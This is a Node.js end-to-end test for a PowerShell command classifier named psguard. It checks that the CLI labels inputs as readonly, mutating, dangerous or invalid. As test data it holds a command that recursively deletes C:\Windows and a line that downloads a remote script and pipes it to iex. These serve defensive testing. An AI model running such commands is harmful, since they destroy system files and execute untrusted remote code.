import { spawnSync } from "node:child_process";

// End-to-end: exercise the real PowerShell parser through the CLI.
// The here-string case is the differentiator: a destructive command inside a
// string must not be reported as a command.

const run = (args, input) => spawnSync("node", ["dist/cli.js", ...args], { encoding: "utf8", input });
const check = (args, input) => {
  const result = run(args, input);
  return { status: result.status, json: JSON.parse(result.stdout), stderr: result.stderr };
};

const readonly = check(["check", "Get-Process | Select-Object -First 3"]);
if (readonly.status !== 0 || readonly.json.verdict !== "readonly") {
  throw new Error(`E2E FAIL: readonly expected 0/readonly, got ${readonly.status}/${readonly.json.verdict}`);
}

const mutating = check(["check", "Set-Content -Path notes.txt -Value hello"]);
if (mutating.status !== 3 || mutating.json.verdict !== "mutating") {
  throw new Error(`E2E FAIL: mutating expected 3/mutating, got ${mutating.status}/${mutating.json.verdict}`);
}

const dangerous = check(["check", "Remove-Item -Recurse -Force C:\\Windows"]);
if (dangerous.status !== 4 || dangerous.json.verdict !== "dangerous") {
  throw new Error(`E2E FAIL: dangerous expected 4/dangerous, got ${dangerous.status}/${dangerous.json.verdict}`);
}

const iex = check(["check", "iwr https://example.test/a.ps1 | iex"]);
if (iex.status !== 4 || iex.json.verdict !== "dangerous") {
  throw new Error(`E2E FAIL: iex expected 4/dangerous, got ${iex.status}/${iex.json.verdict}`);
}

const hereString = check([
  "check",
  "$note = @'\nRemove-Item -Recurse -Force C:\\Windows\n'@\nWrite-Output $note",
]);
if (hereString.status !== 0 || hereString.json.verdict !== "readonly" || hereString.json.hereStrings !== 1) {
  throw new Error(`E2E FAIL: here-string must be readonly, got ${hereString.status}/${hereString.json.verdict}`);
}
if (hereString.json.commands.length !== 1 || hereString.json.commands[0].name.toLowerCase() !== "write-output") {
  throw new Error(`E2E FAIL: here-string content parsed as commands: ${JSON.stringify(hereString.json.commands)}`);
}

const stdin = check(["check", "--stdin"], "Get-Date");
if (stdin.status !== 0 || stdin.json.verdict !== "readonly") {
  throw new Error(`E2E FAIL: --stdin expected 0/readonly, got ${stdin.status}/${stdin.json.verdict}`);
}

const invalid = check(["check", "if ("]);
if (invalid.status !== 2 || invalid.json.verdict !== "invalid") {
  throw new Error(`E2E FAIL: invalid expected 2/invalid, got ${invalid.status}/${invalid.json.verdict}`);
}

console.log("E2E OK: psguard readonly/mutating/dangerous/iex/here-string/stdin/invalid verified");
